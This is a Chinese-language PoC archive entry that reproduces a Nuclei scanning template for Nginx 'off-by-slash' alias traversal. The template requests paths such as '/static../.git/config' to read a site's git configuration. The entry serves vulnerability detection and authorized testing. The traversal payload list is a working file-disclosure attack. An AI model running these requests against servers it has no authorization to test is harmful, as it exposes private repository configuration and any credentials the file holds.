---
title: 'git-config-nginxoffbyslash: Nginx - Git Configuration Exposure'
cve: ''
severity: 中危
type: ''
vendor: nginx
product: git-config-nginx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/git-config-nginxoffbyslash.yaml
biupoc_url: https://poc.biu.life/ti/eGykhfoNpTNy2TQbDMiPxXWnfXRMVg1FjsTeCvwLL5-uL6fiCtuaslMMvnlgX3YvflZxQA36eessuvvjy9dvU3vjxMDaWCBM7_8Az9uC1P8R
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/git-config-nginxoffbyslash.yaml
- https://beaglesecurity.com/blog/vulnerability/nginx-off-by-slash-exposes-git-config.html
- https://www.akto.io/test/nginx-git-configuration-exposure
- https://medium.com/security-simplified/off-by-wut-leaking-source-code-with-nginx-server-misconfiguration-ec06b790cf87
- https://s4e.io/tools/nginx-config-exposure-scanner
---

# git-config-nginxoffbyslash: Nginx - Git Configuration Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eGykhfoNpTNy2TQbDMiPxXWnfXRMVg1FjsTeCvwLL5-uL6fiCtuaslMMvnlgX3YvflZxQA36eessuvvjy9dvU3vjxMDaWCBM7_8Az9uC1P8R) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：git-config-nginx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nginx is vulnerable to git configuration exposure.

## PoC

```yaml
id: git-config-nginxoffbyslash

info:
  name: Nginx - Git Configuration Exposure
  author: organiccrap
  severity: medium
  description: Nginx is vulnerable to git configuration exposure.
  reference:
    - https://beaglesecurity.com/blog/vulnerability/nginx-off-by-slash-exposes-git-config.html
    - https://twitter.com/Random_Robbie/status/1262676628167110656
    - https://github.com/PortSwigger/nginx-alias-traversal/blob/master/off-by-slash.py
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-23
  metadata:
    max-request: 10
  tags: config,exposure,nginx,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - '/static../.git/config'
        - '/js../.git/config'
        - '/images../.git/config'
        - '/img../.git/config'
        - '/css../.git/config'
        - '/assets../.git/config'
        - '/content../.git/config'
        - '/events../.git/config'
        - '/media../.git/config'
        - '/lib../.git/config'

    stop-at-first-match: true
    matchers:
      - type: word
        words:
          - '[core]'
# digest: 4b0a00483046022100f535984f49cc6781cc2a7c828b5a99069999ca26e14d1f0696960c1296d64768022100da32adb739fa52cdabf58664f36f8b5ebe498656e67742d999ff9c1f1eed07aa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_git-config-nginxoffbyslash-nginx-git-configuration-exposure.yaml`](../../pocs/2025/2025_git-config-nginxoffbyslash-nginx-git-configuration-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/git-config-nginxoffbyslash.yaml
- https://beaglesecurity.com/blog/vulnerability/nginx-off-by-slash-exposes-git-config.html
- https://www.akto.io/test/nginx-git-configuration-exposure
- https://medium.com/security-simplified/off-by-wut-leaking-source-code-with-nginx-server-misconfiguration-ec06b790cf87
- https://s4e.io/tools/nginx-config-exposure-scanner
